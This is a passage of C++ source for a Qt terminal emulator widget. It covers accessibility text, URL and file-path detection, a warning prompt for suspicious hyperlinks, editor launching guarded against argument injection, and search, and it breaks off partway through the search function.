// Compose cols [beginCol, endCol) of globalLine into UTF-16 text
// (codepoint 0 -> space, plus combining marks); no trimming. A wide
// character's second cell adds nothing, as in the HTML copy (ANTS-7045).
// selectedText() builds its lines through this too.
QString TerminalWidget::composeCols(int globalLine, int beginCol, int endCol) const {
    QString out;
    if (endCol > beginCol) out.reserve(endCol - beginCol);
    // Append UTF-16 directly: a temporary QString per cell made a
    // whole-scrollback selectedText() allocate once per cell.
    const GlobalRow row = globalRow(globalLine);
    for (int c = beginCol; c < endCol; ++c) {
        const Cell &cell = row.cell(c);
        if (cell.isWideCont) continue;
        Utf16::append(out, scalarOrReplacement(cell.codepoint == 0 ? ' ' : cell.codepoint));
        if (const auto *comb = row.combining(c)) {
            for (uint32_t combCp : *comb)
                Utf16::append(out, scalarOrReplacement(combCp));
        }
    }
    return out;
}

// One emitted line per viewport row (trailing blank cells trimmed),
// with trailing all-blank lines dropped. Line index i == viewport row i.
QStringList TerminalWidget::a11yViewportLines(const FoldedView &view) const {
    const int rows = view.count();
    QStringList lines;
    lines.reserve(rows);
    for (int r = 0; r < rows; ++r) {
        const int gl = view.lineAt(r);
        const int last = a11yLastNonBlankCol(gl);
        lines << (last < 0 ? QString() : composeCols(gl, 0, last + 1));
    }
    while (!lines.isEmpty() && lines.last().isEmpty())
        lines.removeLast();
    return lines;
}

QString TerminalWidget::accessibleText() const {
    return a11yViewportLines(currentView()).join(QLatin1Char('\n'));
}

int TerminalWidget::accessibleCaretOffset() const {
    const auto view = currentView();
    const QStringList lines = a11yViewportLines(view);
    int total = 0;
    for (int i = 0; i < lines.size(); ++i)
        total += lines[i].size() + (i ? 1 : 0);   // +1 per '\n' join

    const int gl = m_grid->scrollbackSize() + effectiveCursorRow();
    const int caretRow = view.rowOf(gl);
    if (caretRow < 0 || caretRow >= lines.size())
        return total;                              // caret scrolled out of view

    int caretCol = effectiveCursorCol();
    const int last = a11yLastNonBlankCol(gl);
    if (caretCol > last + 1) caretCol = last + 1;  // clamp into trimmed content
    if (caretCol < 0) caretCol = 0;

    int acc = 0;
    for (int i = 0; i < caretRow; ++i) acc += lines[i].size() + 1;
    return acc + composeCols(gl, 0, caretCol).size();
}

QRect TerminalWidget::accessibleRectForOffset(int offset) const {
    if (offset < 0 || m_cellWidth <= 0 || m_cellHeight <= 0) return {};
    const auto view = currentView();
    const QStringList lines = a11yViewportLines(view);
    int acc = 0;
    for (int i = 0; i < lines.size(); ++i) {
        const int lineLen = lines[i].size();
        if (offset >= acc && offset < acc + lineLen) {
            const int inLine = offset - acc;       // UTF-16 index within line i
            const GlobalRow row = globalRow(view.lineAt(i));
            const int cols = m_grid->cols();
            int used = 0;
            for (int c = 0; c < cols; ++c) {
                const int clen = row.composedUnits(c);
                if (inLine < used + clen)
                    return QRect(m_padding + c * m_cellWidth,
                                 gridTop() + i * m_cellHeight,
                                 m_cellWidth, m_cellHeight);
                used += clen;
            }
            return {};
        }
        acc += lineLen;
        if (i < lines.size() - 1) {
            if (offset == acc) return {};          // '\n' separator offset
            acc += 1;
        }
    }
    return {};
}

int TerminalWidget::accessibleOffsetAt(const QPoint &widgetPos) const {
    if (m_cellWidth <= 0 || m_cellHeight <= 0) return -1;
    if (widgetPos.x() < m_padding || widgetPos.y() < gridTop()) return -1;
    const int col = (widgetPos.x() - m_padding) / m_cellWidth;
    const int row = (widgetPos.y() - gridTop()) / m_cellHeight;
    const auto view = currentView();
    const QStringList lines = a11yViewportLines(view);
    if (row < 0 || row >= lines.size()) return -1;
    if (col < 0 || col >= m_grid->cols()) return -1;
    const int gl = view.lineAt(row);
    // A point over a wide character's second column is that character.
    const int glyphCol = (col > 0 && cellAtGlobal(gl, col).isWideCont) ? col - 1 : col;
    const int prefix = composeCols(gl, 0, glyphCol).size();
    if (prefix >= lines[row].size()) return -1;    // padding / past trimmed end / blank area
    int acc = 0;
    for (int i = 0; i < row; ++i) acc += lines[i].size() + 1;
    return acc + prefix;
}

void TerminalWidget::notifyAccessibilityChanged() {
    if (!QAccessible::isActive()) return;          // zero cost when no AT
    QAccessibleTextCursorEvent ev(this, accessibleCaretOffset());
    QAccessible::updateAccessibility(&ev);
}

void TerminalWidget::copySelection() {
    if (!m_hasSelection) return;
    QString text = selectedText();
    if (!text.isEmpty()) {
        clipboardguard::writeText(text,
            clipboardguard::Source::Trusted);
    }
}

// --- URL and File Path Detection ---

void TerminalWidget::invalidateSpanCaches() const {
    // Targeted invalidation: only drop cache entries for screen lines that the
    // grid has flagged dirty since the last paint. Scrollback lines, which the
    // grid doesn't track mutations on, are left alone — they're immutable once
    // pushed. Big win on high-throughput output that only touches a few lines.
    const int scrollbackSize = m_grid->scrollbackSize();
    const int rows = m_grid->rows();
    for (int r = 0; r < rows; ++r) {
        if (m_grid->screenLineDirty(r)) {
            int gl = scrollbackSize + r;
            m_urlSpanCache.erase(gl);
            m_hlSpanCache.erase(gl);
        }
    }
    // ANTS-1134 / ANTS-3452 — when scrollback grows (push count
    // increased since last paint), scrollback entries keyed by the
    // volatile globalLine integer can re-alias a different historical
    // line. The original fix dropped BOTH caches wholesale on any push;
    // correct, but during streaming that fires every frame and forces
    // detectUrls (2 regexes + a full-line QString) to re-run over the
    // whole viewport each paint.
    //
    // ANTS-3452 refinement: a *pure append* leaves every existing
    // scrollback index content-stable — only the band [oldSize,
    // newSize+rows) can alias different content (the rows that just
    // scrolled from screen into scrollback, plus the fresh screen rows).
    // Detect the pure-append case with the exact identity newSize ==
    // oldSize + pushDelta: any ring eviction breaks the equality and
    // falls through to the wholesale clear, so the optimisation is
    // self-correcting. In that case erase only the band and keep the
    // immutable scrollback entries cached. A large between-paint jump
    // (bandWidth > kSpanCacheBandCap) also falls back to the wholesale
    // clear so the band loop can't run away.
    //
    // ANTS-2119 — a resize reflow now advances pushDelta too (the reflow
    // overflow push increments scrollbackPushed). A pure-overflow reflow
    // (no eviction) appends to the back while [0, oldSize) keep their
    // index + content, so the band-erase is still correct; a width reflow
    // that repartitions existing scrollback also evicts/renumbers, which
    // breaks the identity and falls back to the wholesale clear as before.
    static constexpr int kSpanCacheBandCap = 4096;
    const uint64_t pushedNow = m_grid->scrollbackPushed();
    // A scrollback clear shrinks it with no push, renumbering every line.
    if (pushedNow != m_lastScrollbackPushed || scrollbackSize != m_lastScrollbackSize) {
        const uint64_t pushDelta = pushedNow - m_lastScrollbackPushed;
        const int oldSize = m_lastScrollbackSize;
        const bool pureAppend =
            oldSize >= 0 &&
            static_cast<uint64_t>(scrollbackSize) ==
                static_cast<uint64_t>(oldSize) + pushDelta;
        const long bandWidth =
            static_cast<long>(scrollbackSize) + rows - oldSize;
        if (pureAppend && bandWidth >= 0 && bandWidth <= kSpanCacheBandCap) {
            for (int gl = oldSize; gl < scrollbackSize + rows; ++gl) {
                m_urlSpanCache.erase(gl);
                m_hlSpanCache.erase(gl);
            }
        } else {
            m_urlSpanCache.clear();
            m_hlSpanCache.clear();
        }
        m_lastScrollbackPushed = pushedNow;
        m_lastScrollbackSize = scrollbackSize;
    }
    m_grid->clearAllScreenDirty();
    m_spanCacheDirty = false;
}

template <typename Visit>
void TerminalWidget::forEachLineCell(int globalLine, Visit &&visit) const {
    const int cols = m_grid->cols();
    for (int c = 0; c < cols; ++c) {
        const Cell &cell = cellAtGlobal(globalLine, c);
        visit(c, cell, cell.codepoint == 0 ? uint32_t(' ') : cell.codepoint,
              combiningAt(globalLine, c));
    }
}

QString TerminalWidget::lineText(int globalLine) const {
    int cols = m_grid->cols();

    // ANTS-2000 — a history line is read directly: one row lookup and one
    // combining-map lookup per line, instead of a bounds-checked lookup of
    // both per cell. Output is identical to the per-cell loop below, which
    // a screen line needs for the frozen-snapshot fallbacks
    // (tests/features/terminal_search_scan).
    if (globalLine >= 0 && globalLine < m_grid->scrollbackSize())
        return cellLineText(m_grid->scrollbackLine(globalLine),
                            m_grid->scrollbackCombining(globalLine), cols);

    QString text;
    text.reserve(qsizetype(cols) * 2);
    forEachLineCell(globalLine, [&](int, const Cell &, uint32_t cp,
                                    const std::vector<uint32_t> *comb) {
        Utf16::append(text, cp);
        if (comb)
            for (uint32_t combCp : *comb) Utf16::append(text, combCp);
    });
    return text;
}

TerminalWidget::LineColumns TerminalWidget::lineColumns(int globalLine) const {
    // A wide character is one unit in its own cell plus a blank unit for its
    // continuation cell; the first unit's lastCol covers both, so a span
    // ending on it paints the whole glyph.
    const int cols = m_grid->cols();
    LineColumns lc;
    lc.startCol.reserve(cols + 1);
    lc.lastCol.reserve(cols);
    forEachLineCell(globalLine, [&](int c, const Cell &cell, uint32_t cp,
                                    const std::vector<uint32_t> *comb) {
        int n = Utf16::units(cp);
        if (comb)
            for (uint32_t combCp : *comb) n += Utf16::units(combCp);
        const int last = (cell.isWideChar && c + 1 < cols &&
                          cellAtGlobal(globalLine, c + 1).isWideCont) ? c + 1 : c;
        for (int k = 0; k < n; ++k) {
            lc.startCol.push_back(c);
            lc.lastCol.push_back(last);
        }
    });
    lc.startCol.push_back(cols);
    return lc;
}

int TerminalWidget::LineColumns::columnAt(qsizetype offset) const {
    if (startCol.isEmpty()) return 0;
    return startCol[std::clamp<qsizetype>(offset, 0, startCol.size() - 1)];
}

int TerminalWidget::LineColumns::lastColumnBefore(qsizetype endOffset) const {
    if (lastCol.isEmpty()) return 0;
    if (endOffset <= 0) return columnAt(0) - 1;
    return lastCol[std::min<qsizetype>(endOffset, lastCol.size()) - 1];
}

qsizetype TerminalWidget::LineColumns::offsetAt(int col) const {
    // startCol is non-decreasing and ends with the grid width.
    return std::lower_bound(startCol.begin(), startCol.end(), col) - startCol.begin();
}

std::vector<std::pair<int, int>> TerminalWidget::urlSpanColumnsForTest(int globalLine) const {
    std::vector<std::pair<int, int>> out;
    for (const auto &s : detectUrls(globalLine)) out.emplace_back(s.startCol, s.endCol);
    return out;
}

std::vector<std::pair<int, int>> TerminalWidget::searchMatchColumnsForTest(int globalLine) const {
    std::vector<std::pair<int, int>> out;
    for (const auto &m : m_searchMatches)
        if (m.globalLine == globalLine) out.emplace_back(m.col, m.col + m.length - 1);
    return out;
}

const std::vector<TerminalWidget::UrlSpan> &
TerminalWidget::urlSpansForLine(int globalLine) const {
    // ANTS-1841 — find-or-compute against the per-line span cache. The
    // cache is invalidated lazily at paint (invalidateSpanCaches via
    // m_spanCacheDirty), so an entry filled from an event handler while
    // the cache is dirty is correctly dropped on the next paint. The
    // returned reference is valid until the next mutation of
    // m_urlSpanCache; every caller consumes it within the same statement
    // block, so a later emplace can't dangle it.
    auto it = m_urlSpanCache.find(globalLine);
    if (it == m_urlSpanCache.end())
        it = m_urlSpanCache.emplace(globalLine, detectUrls(globalLine)).first;
    return it->second;
}

// The highlight-rule spans on a line, from m_hlSpanCache; computed and
// memoised on a miss, under the same lifetime as urlSpansForLine's.
// ANTS-5077 — with no rules there is nothing to match, so no cache entry
// is made for the line.
const std::vector<TerminalWidget::PaintHighlightSpan> &
TerminalWidget::highlightSpansForLine(int globalLine) const {
    static const std::vector<PaintHighlightSpan> kNoHighlightSpans;
    if (!m_highlightRules.empty()) {
        auto hlCacheIt = m_hlSpanCache.find(globalLine);
        if (hlCacheIt == m_hlSpanCache.end()) {
            std::vector<PaintHighlightSpan> computed;
            QString lt = lineText(globalLine);
            std::optional<LineColumns> ltCols;   // offsets → cells, on first match
            for (const auto &rule : m_highlightRules) {
                auto it = rule.pattern.globalMatch(lt);
                while (it.hasNext()) {
                    auto m = it.next();
                    if (m.capturedLength() <= 0) continue;
                    if (!ltCols) ltCols = lineColumns(globalLine);
                    computed.push_back({ltCols->columnAt(m.capturedStart()),
                                        ltCols->lastColumnBefore(m.capturedEnd()),
                                        rule.fg, rule.bg});
                }
            }
            hlCacheIt = m_hlSpanCache.emplace(globalLine, std::move(computed)).first;
        }
        return hlCacheIt->second;
    }
    return kNoHighlightSpans;
}

std::vector<TerminalWidget::UrlSpan> TerminalWidget::detectUrls(int globalLine) const {
    // URL pattern
    static QRegularExpression urlRe(
        R"((https?://|ftp://|file://)[^\s<>"'\)\]}{,;]+)",
        QRegularExpression::CaseInsensitiveOption
    );

    // File path with optional line:col (compiler/linter output)
    // Matches: /abs/path.ext:line:col, ./rel/path.ext:line, src/file.cpp:42:10, file.rs:17
    static QRegularExpression filePathRe(
        R"RE((?:^|[\s("'])((\.{0,2}/)?[a-zA-Z0-9_\-./]+\.[a-zA-Z0-9_]+(?::(\d+)(?::(\d+))?)?)(?=[\s)"',;:\]}>]|$))RE"
    );

    std::vector<UrlSpan> spans;

    // OSC 8 explicit hyperlinks first (highest priority)
    int scrollbackSize = m_grid->scrollbackSize();
    const std::vector<HyperlinkSpan> *hlSpans = nullptr;
    if (globalLine >= 0 && globalLine < scrollbackSize) {
        hlSpans = &m_grid->scrollbackHyperlinks(globalLine);
    } else {
        // The links of the row as shown: the snapshot's while one is held, as
        // globalRow does for the text.
        int sr = globalLine - scrollbackSize;
        if (sr >= 0 && sr < m_grid->rows()) {
            const std::size_t frozen = frozenRowFor(sr);
            hlSpans = frozen < m_frozenScreenHyperlinks.size()
                          ? &m_frozenScreenHyperlinks[frozen]
                          : &m_grid->screenHyperlinks(sr);
        }
    }
    if (hlSpans) {
        for (const auto &hl : *hlSpans) {
            spans.push_back({hl.startCol, hl.endCol,
                             QString::fromStdString(hl.uri), false, true});
        }
    }

    QString text = lineText(globalLine);
    // Regex offsets are UTF-16 units; spans hold cell columns. The map is
    // built only for a line that has a match.
    std::optional<LineColumns> lineCols;
    const auto colsOf = [&]() -> const LineColumns & {
        if (!lineCols) lineCols = lineColumns(globalLine);
        return *lineCols;
    };

    // ANTS-8069 — what each OSC 8 link shows, for openHyperlink's check. Links
    // to one host that touch read as one word on screen, so they are read as
    // one here: "github" and ".com" in two links must not pass as two labels.
    std::vector<std::size_t> order(spans.size());
    std::iota(order.begin(), order.end(), std::size_t(0));
    std::stable_sort(order.begin(), order.end(), [&spans](std::size_t a, std::size_t b) {
        return spans[a].startCol < spans[b].startCol;
    });
    for (std::size_t i = 0; i < order.size();) {
        const QString host = QUrl(spans[order[i]].url).host();
        int endCol = spans[order[i]].endCol;
        std::size_t next = i + 1;
        for (; next < order.size() && spans[order[next]].startCol <= endCol + 1
               && QUrl(spans[order[next]].url).host() == host; ++next)
            endCol = std::max(endCol, spans[order[next]].endCol);
        const qsizetype from = colsOf().offsetAt(spans[order[i]].startCol);
        const QString visible = text.mid(from, colsOf().offsetAt(endCol + 1) - from);
        for (; i < next; ++i) spans[order[i]].visible = visible;
    }

    // Detect URLs
    auto it = urlRe.globalMatch(text);
    while (it.hasNext()) {
        auto match = it.next();
        QString url = match.captured();
        qsizetype end = match.capturedEnd();
        while (end - 1 > match.capturedStart() &&
               (url.endsWith('.') || url.endsWith(',') || url.endsWith(':'))) {
            url.chop(1);
            --end;
        }
        spans.push_back({colsOf().columnAt(match.capturedStart()),
                         colsOf().lastColumnBefore(end), url, false, false});
    }

    // Detect file paths with line numbers (e.g., src/main.cpp:42)
    auto it2 = filePathRe.globalMatch(text);
    while (it2.hasNext()) {
        auto match = it2.next();
        QString path = match.captured(1);
        int startCol = colsOf().columnAt(match.capturedStart(1));
        int endCol = colsOf().lastColumnBefore(match.capturedEnd(1));

        // Verify it looks like a real file path (has a file extension)
        // Skip if it overlaps with an existing URL span
        bool overlaps = false;
        for (const auto &s : spans) {
            if (startCol <= s.endCol && endCol >= s.startCol) {
                overlaps = true;
                break;
            }
        }
        if (!overlaps) {
            // Accept paths with '/' or paths with :line (compiler output)
            bool hasLineNum = match.capturedStart(3) >= 0;
            if (path.contains('/') || hasLineNum) {
                spans.push_back({startCol, endCol, path, true, false});
            }
        }
    }

    return spans;
}

TerminalWidget::HyperlinkWarning
TerminalWidget::classifyHyperlink(const QString &visibleLabel, const QString &url) {
    const QString actualHost = QUrl(url).host().toLower();
    if (actualHost.isEmpty())
        return HyperlinkWarning::None;   // e.g. mailto: — no host to spoof.

    // Extract a candidate hostname from the visible label: `scheme://host` or a
    // bare hostname token, anywhere in the label (an embedded host still counts).
    static const QRegularExpression hostRe(
        R"((?:[a-z][a-z0-9+.\-]*://)?((?:[a-z0-9](?:[a-z0-9\-]*[a-z0-9])?\.)+[a-z]{2,}))",
        QRegularExpression::CaseInsensitiveOption);
    QString visibleHost;
    const auto m = hostRe.match(visibleLabel);
    if (m.hasMatch()) visibleHost = m.captured(1).toLower();

    // Strip leading "www." — many labels write github.com for www.github.com.
    const auto strip = [](QString h) {
        if (h.startsWith(QLatin1String("www."))) h = h.mid(4);
        return h;
    };

    if (!visibleHost.isEmpty()) {
        // Classic homograph: the label looks like a host — flag only a mismatch.
        return strip(visibleHost) == strip(actualHost)
                   ? HyperlinkWarning::None
                   : HyperlinkWarning::LabelHostMismatch;
    }

    // ANTS-2119 M2 — the label carries no hostname (the "Download"/"click here"
    // phishing shape). Prompting on every benign descriptive label would be
    // confirmation fatigue, so warn only when the destination is objectively
    // suspicious: a punycode/IDN homograph, or a bare non-loopback IP literal
    // (legitimate hyperlinks rarely target raw public IPs; dev-server loopback /
    // link-local addresses are exempted so http://127.0.0.1 links don't nag).
    // QUrl::host() returns the DECODED (Unicode) host, so test the ACE form for
    // the xn-- prefix and the decoded form for any non-ASCII lookalike glyphs.
    const QString aceHost = QUrl(url).host(QUrl::FullyEncoded).toLower();
    if (aceHost.contains(QLatin1String("xn--")))
        return HyperlinkWarning::SuspiciousDestination;
    for (const QChar c : actualHost)
        if (c.unicode() > 127) return HyperlinkWarning::SuspiciousDestination;
    const QHostAddress addr(actualHost);
    if (!addr.isNull() && !addr.isLoopback() && !addr.isLinkLocal())
        return HyperlinkWarning::SuspiciousDestination;

    return HyperlinkWarning::None;
}

// NOLINTNEXTLINE(performance-unnecessary-value-param) — by value on purpose (ANTS-5028)
void TerminalWidget::openHyperlink(UrlSpan span) {
    // Phishing check: only relevant for OSC 8 where the visible text ≠ URL.
    if (span.isOsc8) {
        const QString &visible = span.visible;
        const HyperlinkWarning warn = classifyHyperlink(visible, span.url);
        if (warn != HyperlinkWarning::None) {
            const QString actualHost = QUrl(span.url).host().toLower();
            QMessageBox box(this);
            box.setWindowTitle("Suspicious hyperlink");
            box.setIcon(QMessageBox::Warning);
            if (warn == HyperlinkWarning::LabelHostMismatch) {
                static const QRegularExpression hostRe(
                    R"((?:[a-z][a-z0-9+.\-]*://)?((?:[a-z0-9](?:[a-z0-9\-]*[a-z0-9])?\.)+[a-z]{2,}))",
                    QRegularExpression::CaseInsensitiveOption);
                const auto m = hostRe.match(visible);
                const QString visibleHost =
                    m.hasMatch() ? m.captured(1).toLower() : visible;
                box.setText(QString("The link text says %1 but the URL points to %2.")
                                .arg(visibleHost, actualHost));
            } else {
                box.setText(QString("This link points to %1, which looks "
                                    "suspicious (a disguised or raw-address host).")
                                .arg(actualHost));
            }
            box.setInformativeText(QString("Destination:\n%1").arg(span.url));
            box.setStandardButtons(QMessageBox::Open | QMessageBox::Cancel);
            box.setDefaultButton(QMessageBox::Cancel);
            if (box.exec() != QMessageBox::Open) return;
        }
    }
    // ANTS-6654 — a file:// URL printed as plain text hands a local file to
    // its default application, so it opens only once the user agrees.
    if (!span.isOsc8 && QUrl(span.url).isLocalFile()
        && !confirmOpenLocalFile(QUrl(span.url).toLocalFile())) return;
    // ants-audit: scheme-validated — OSC 8 URLs filtered to
    // http/https/mailto at ingestion (TerminalGrid::handleOsc); URLs found in
    // plain text are http(s), ftp or file (file:// asks first, above); bare
    // file-path spans go through openFileAtPath, never here.
    QDesktopServices::openUrl(QUrl(span.url));
}

bool TerminalWidget::confirmOpenLocalFile(const QString &path) {
    QMessageBox box(this);
    box.setWindowTitle("Open local file");
    box.setIcon(QMessageBox::Question);
    box.setText(QString("Open this file with its default application?"));
    box.setInformativeText(path);
    box.setStandardButtons(QMessageBox::Open | QMessageBox::Cancel);
    box.setDefaultButton(QMessageBox::Cancel);
    return box.exec() == QMessageBox::Open;
}

std::optional<terminalref::Reference>
TerminalWidget::referenceAtCell(const CellPos &cell) const {
    const QString text = lineText(cell.line);
    if (text.isEmpty()) return std::nullopt;
    return terminalref::referenceAt(text, lineColumns(cell.line).offsetAt(cell.col));
}

void TerminalWidget::openUrlSpan(UrlSpan span) {
    if (span.isFilePath) openFileAtPath(span.url);
    else openHyperlink(std::move(span));
}

void TerminalWidget::openFileAtPath(const QString &path) {
    // Parse path:line:col format
    QString filePath = path;
    int line = -1;
    int col = -1;

    static QRegularExpression lineColRe(R"(^(.+):(\d+)(?::(\d+))?$)");
    auto match = lineColRe.match(path);
    if (match.hasMatch()) {
        filePath = match.captured(1);
        line = match.captured(2).toInt();
        if (match.lastCapturedIndex() >= 3 && !match.captured(3).isEmpty())
            col = match.captured(3).toInt();
    }

    // Resolve relative paths using shell's actual CWD
    QFileInfo fi(filePath);
    if (!fi.isAbsolute()) {
        QStringList tryPaths;
        // Get shell's CWD from /proc if possible
        {
            pid_t pid = ptyChildPid();
            if (pid > 0) {
                QString cwdLink = QString("/proc/%1/cwd").arg(pid);
                QFileInfo cwdInfo(cwdLink);
                if (cwdInfo.exists())
                    tryPaths.append(cwdInfo.symLinkTarget() + "/" + filePath);
            }
        }
        tryPaths.append(QDir::currentPath() + "/" + filePath);
        tryPaths.append(QDir::homePath() + "/" + filePath);
        for (const QString &p : tryPaths) {
            if (QFileInfo::exists(p)) {
                filePath = p;
                break;
            }
        }
    }

    // Determine editor command
    QString editor = m_editorCommand;
    if (editor.isEmpty()) {
        // Auto-detect: try VS Code, Kate, then xdg-open
        if (QStandardPaths::findExecutable("code").size())
            editor = "code";
        else if (QStandardPaths::findExecutable("kate").size())
            editor = "kate";
        else
            editor = "xdg-open";
    }

    // Editor-specific argv shapes for path:line:col jump. Keep this list of
    // common Linux editors in sync with what users typically set as their
    // editor_command — without per-editor handling we'd just open at line 1
    // even when the click came from a `src/foo.cpp:42:10` capture, which
    // defeats the point of the semantic-history click. Reference syntax:
    //   code         --goto <path>:<line>[:<col>]
    //   code-insiders --goto … (same as code)
    //   codium/vscodium --goto … (VSCodium)
    //   kate         -l <line> [-c <col>] <path>
    //   subl/sublime_text <path>:<line>[:<col>]
    //   nvim/vim/vi/ex +<line> <path>
    //   nano         +<line>[,<col>] <path>
    //   helix/hx     <path>:<line>[:<col>]
    //   micro        <path>:<line>[:<col>]
    //   jetbrains (idea, pycharm, clion, goland, webstorm, rider, …)
    //                --line <line> [--column <col>] <path>
    // Argv-injection guard.
    // The `path` argument here originates from terminal output (file-
    // path span detection on PTY bytes), so a hostile remote shell can
    // produce `--some-flag` or `-rf` looking strings. If we just append
    // `filePath` to argv, the editor parses it as a flag rather than a
    // path, leading to "-rf reaches rm-equivalents in the editor's
    // pre-flight" / "--cmd injection" / etc.
    //
    // Defense: (a) for editors that take the path as a *separate* argv
    // element, insert `--` before the path so the editor's flag parser
    // stops; (b) for editors that take `path:line` as a *combined*
    // single argument, prepend `./` to any path starting with `-` so
    // it doesn't lead with a flag character. The `./` prefix is
    // resolved by the editor's filesystem layer the same way as the
    // bare path.
    auto pathSafe = [](const QString &p) -> QString {
        return p.startsWith('-') ? QStringLiteral("./") + p : p;
    };
    const QString filePathSafe = pathSafe(filePath);

    QStringList args;
    QString editorBase = QFileInfo(editor).fileName();
    auto isCodeFamily = [&]() {
        return editorBase == "code" || editorBase == "code-insiders"
            || editorBase == "codium" || editorBase == "vscodium";
    };
    auto isJetBrains = [&]() {
        static const QStringList jb = {
            "idea", "pycharm", "clion", "goland", "webstorm",
            "rider", "rubymine", "phpstorm", "datagrip"
        };
        return jb.contains(editorBase);
    };
    if (line > 0) {
        if (isCodeFamily()) {
            args << "--goto" << QString("%1:%2%3").arg(
                filePathSafe, QString::number(line),
                col > 0 ? QString(":%1").arg(col) : QString());
        } else if (editorBase == "kate") {
            args << "-l" << QString::number(line);
            if (col > 0) args << "-c" << QString::number(col);
            args << "--" << filePathSafe;
        } else if (editorBase == "subl" || editorBase == "sublime_text"
                || editorBase == "hx" || editorBase == "helix"
                || editorBase == "micro") {
            // These editors all accept the same path:line:col goto syntax
            // VSCode's --goto uses internally — append directly.
            args << QString("%1:%2%3").arg(
                filePathSafe, QString::number(line),
                col > 0 ? QString(":%1").arg(col) : QString());
        } else if (editorBase == "nvim" || editorBase == "vim"
                || editorBase == "vi"   || editorBase == "ex") {
            // vi-family: +N file (col jump goes via -c "normal Mc|" — too
            // hostile for a casual click; line-only is the sensible default).
            args << QString("+%1").arg(line) << "--" << filePathSafe;
        } else if (editorBase == "nano") {
            // nano: +line[,col] file
            args << (col > 0 ? QString("+%1,%2").arg(line).arg(col)
                             : QString("+%1").arg(line))
                 << "--" << filePathSafe;
        } else if (isJetBrains()) {
            args << "--line" << QString::number(line);
            if (col > 0) args << "--column" << QString::number(col);
            args << "--" << filePathSafe;
        } else {
            // Unknown editor — best-effort: just pass the path. If users
            // need line jump for an editor not above, they can set
            // editor_command to one of the recognized names (or wrap their
            // editor in a small shell script that translates).
            args << "--" << filePathSafe;
        }
    } else {
        args << "--" << filePathSafe;
    }
    // ANTS-6654 — xdg-utils before 1.2 rejects `--` as an unknown option.
    // pathSafe already keeps the path from reading as a flag.
    if (editorBase == "xdg-open") {
        args.removeAll(QStringLiteral("--"));
        // It is not an editor: it hands the file to its default application.
        if (!confirmOpenLocalFile(filePath)) return;
    }

    // ANTS-6654 — a launch that fails says so.
    if (!QProcess::startDetached(editor, args))
        emit captureFailed(tr("Could not open %1 with %2").arg(filePath, editor));
}

// --- Search ---

void TerminalWidget::placeOverlays() {
    m_searchBar->setGeometry(0, 0, width(), 36);
    if (!m_scratchpad) return;
    const int margin = std::min(40, width() / 10);
    const int padHeight = std::min(200, height());
    m_scratchpad->setGeometry(margin, (height() - padHeight) / 2, width() - margin * 2, padHeight);
}

void TerminalWidget::showSearchBar() {
    m_searchVisible = true;
    placeOverlays();
    applySearchBarStyle();
    m_searchBar->show();
    m_searchInput->setFocus();
    m_searchInput->selectAll();
    recalcGridSize();
    // hideSearchBar kept the text and dropped its matches.
    if (!m_searchRe && !m_searchInput->text().isEmpty()) performSearch();
    update();
}

// ANTS-7253 — the search bar's one stylesheet, from the current theme.
// showSearchBar and applyThemeColors both use it, so a theme change keeps
// the toggle buttons' checked style and an invalid pattern's border.
void TerminalWidget::applySearchBarStyle() {
    QColor bg = m_grid->defaultBg();
    QColor fg = m_grid->defaultFg();
    QColor barBg = bg.darker(110);
    QColor borderColor = m_bracketHighlightBg;
    QColor accentBg = m_searchCurrentBg;
    QColor accentFg = m_searchCurrentFg;
    QString barStyle = QString(
        "QWidget#searchBar { background-color: %1; border-bottom: 1px solid %2; }"
        "QLabel { color: %5; }"
        "QPushButton { background: transparent; color: %5; border: 1px solid transparent; border-radius: 4px; font-size: 12px; }"
        "QPushButton:hover { color: %4; }"
        "QPushButton:checked { background: %6; color: %7; border: 1px solid %6; }"
    ).arg(barBg.name(), borderColor.name(), bg.name(), fg.name(),
          fg.darker(130).name(), accentBg.name(), accentFg.name());
    QString inputBase = QString(
        "QLineEdit { background: %1; color: %2; border: 1px solid %3; border-radius: 4px; padding: 2px 6px; }"
    ).arg(bg.name(), fg.name(), borderColor.name());
    m_searchBar->setStyleSheet(barStyle);
    m_searchInput->setProperty("baseStyle", inputBase);
    applySearchInputStyle(m_searchPatternInvalid);
}

// The input's base style, with a red border while the pattern is invalid.
void TerminalWidget::applySearchInputStyle(bool invalid) {
    const QString base = m_searchInput->property("baseStyle").toString();
    m_searchInput->setStyleSheet(
        invalid ? base + " QLineEdit { border: 1px solid #f38ba8; }" : base);
}

void TerminalWidget::hideSearchBar() {
    m_searchVisible = false;
    m_searchBar->hide();
    m_searchDebounce.stop();
    m_searchScanTimer.stop();
    m_searchScanNext = -1;
    m_searchPickPending = false;
    m_searchMatches.clear();
    m_searchMatchesCapped = false;
    m_searchRe.reset();
    m_currentMatchIdx = -1;
    m_searchText.clear();
    m_searchPatternInvalid = false;
    setFocus();
    recalcGridSize();
    update();
}

void TerminalWidget::appendLineMatches(const QRegularExpression &re, int gl,
                                       std::vector<SearchMatch> &out) {
    QString text = lineText(gl);
    // ANTS-2000 — search ignores the blanks that pad a line to the grid
    // width, so a query of spaces does not match every empty cell (user
    // decision 2026-09-12). Trailing spaces a program printed are lost
    // with them. Only the tail is cut, so match columns are unchanged.
    qsizetype end = text.size();
    while (end > 0 && text.at(end - 1) == QLatin1Char(' ')) --end;
    text.truncate(end);
    // Match offsets are UTF-16 units; a match is stored in cells. The
    // map is built only for a line that has a match.
    std::optional<LineColumns> textCols;
    auto it = re.globalMatch(text);
    while (it.hasNext()) {
        auto m = it.next();
        int len = static_cast<int>(m.capturedLength());
        if (len <= 0) {
            // Zero-width match (e.g. `\b`, `^`): nothing to highlight. Skip
            // it and keep scanning; the iterator advances past an empty
            // match itself. `break` here dropped every later match on the
            // line (ANTS-5078).
            continue;
        }
        if (!textCols) textCols = lineColumns(gl);
        const int startCol = textCols->columnAt(m.capturedStart());
        const int lastCol = textCols->lastColumnBefore(m.capturedEnd());
        out.push_back({gl, startCol, lastCol - startCol + 1});
    }
}

void TerminalWidget::performSearch() {
    m_searchText = m_searchInput->text();
    m_searchScanTimer.stop();
    m_searchScanNext = -1;
    m_searchPickPending = false;
    m_searchMatches.clear();
    m_searchMatchesCapped = false;
    m_searchRe.reset();
    m_currentMatchIdx = -1;
    m_searchPatternInvalid = false;

    auto applyInputStyle = [this](bool invalid) { applySearchInputStyle(invalid); };

    if (m_searchText.isEmpty()) {
        m_searchLabel->setText("0/0");
        applyInputStyle(false);
        update();
        return;
    }

    // Build the effective pattern. Non-regex mode → escape user input; whole-word wraps in \b.
    QString effectivePattern = m_searchRegexMode
        ? m_searchText
        : QRegularExpression::escape(m_searchText);
    if (m_searchWholeWord) {
